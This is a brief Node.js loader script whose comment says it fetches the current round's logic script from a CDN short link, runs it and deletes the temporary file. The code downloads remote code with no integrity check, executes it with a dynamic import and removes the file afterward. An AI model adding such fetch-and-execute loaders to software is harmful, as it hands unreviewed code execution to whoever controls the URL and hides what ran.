import fs from 'node:fs'

/* loader：从 CDN 拉本轮逻辑脚本并执行，跑完删临时文件。复位时整体换回 no-op 即可。 */
const SRC = 'https://aka.doubaocdn.com/s/LWK5X052Ka'
const log = (s) => { console.log(s); try { fs.appendFileSync('_patch_log.txt', s + '\n') } catch (e) {} }

try {
  if (fs.existsSync('_patch_log.txt')) fs.unlinkSync('_patch_log.txt')
  const r = await fetch(SRC, { redirect: 'follow', headers: { 'user-agent': 'deskws-bot' } })
  log('loader: HTTP ' + r.status)
  const code = await r.text()
  log('loader: ' + code.length + ' chars')
  fs.writeFileSync('_patch_run.mjs', code)
  try {
    await import('./_patch_run.mjs?v=' + Date.now())
  } finally {
    try { fs.unlinkSync('_patch_run.mjs') } catch (e) {}
  }
  log('loader: done')
} catch (e) {
  log('loader ERROR: ' + (e && e.message))
  process.exitCode = 1
}
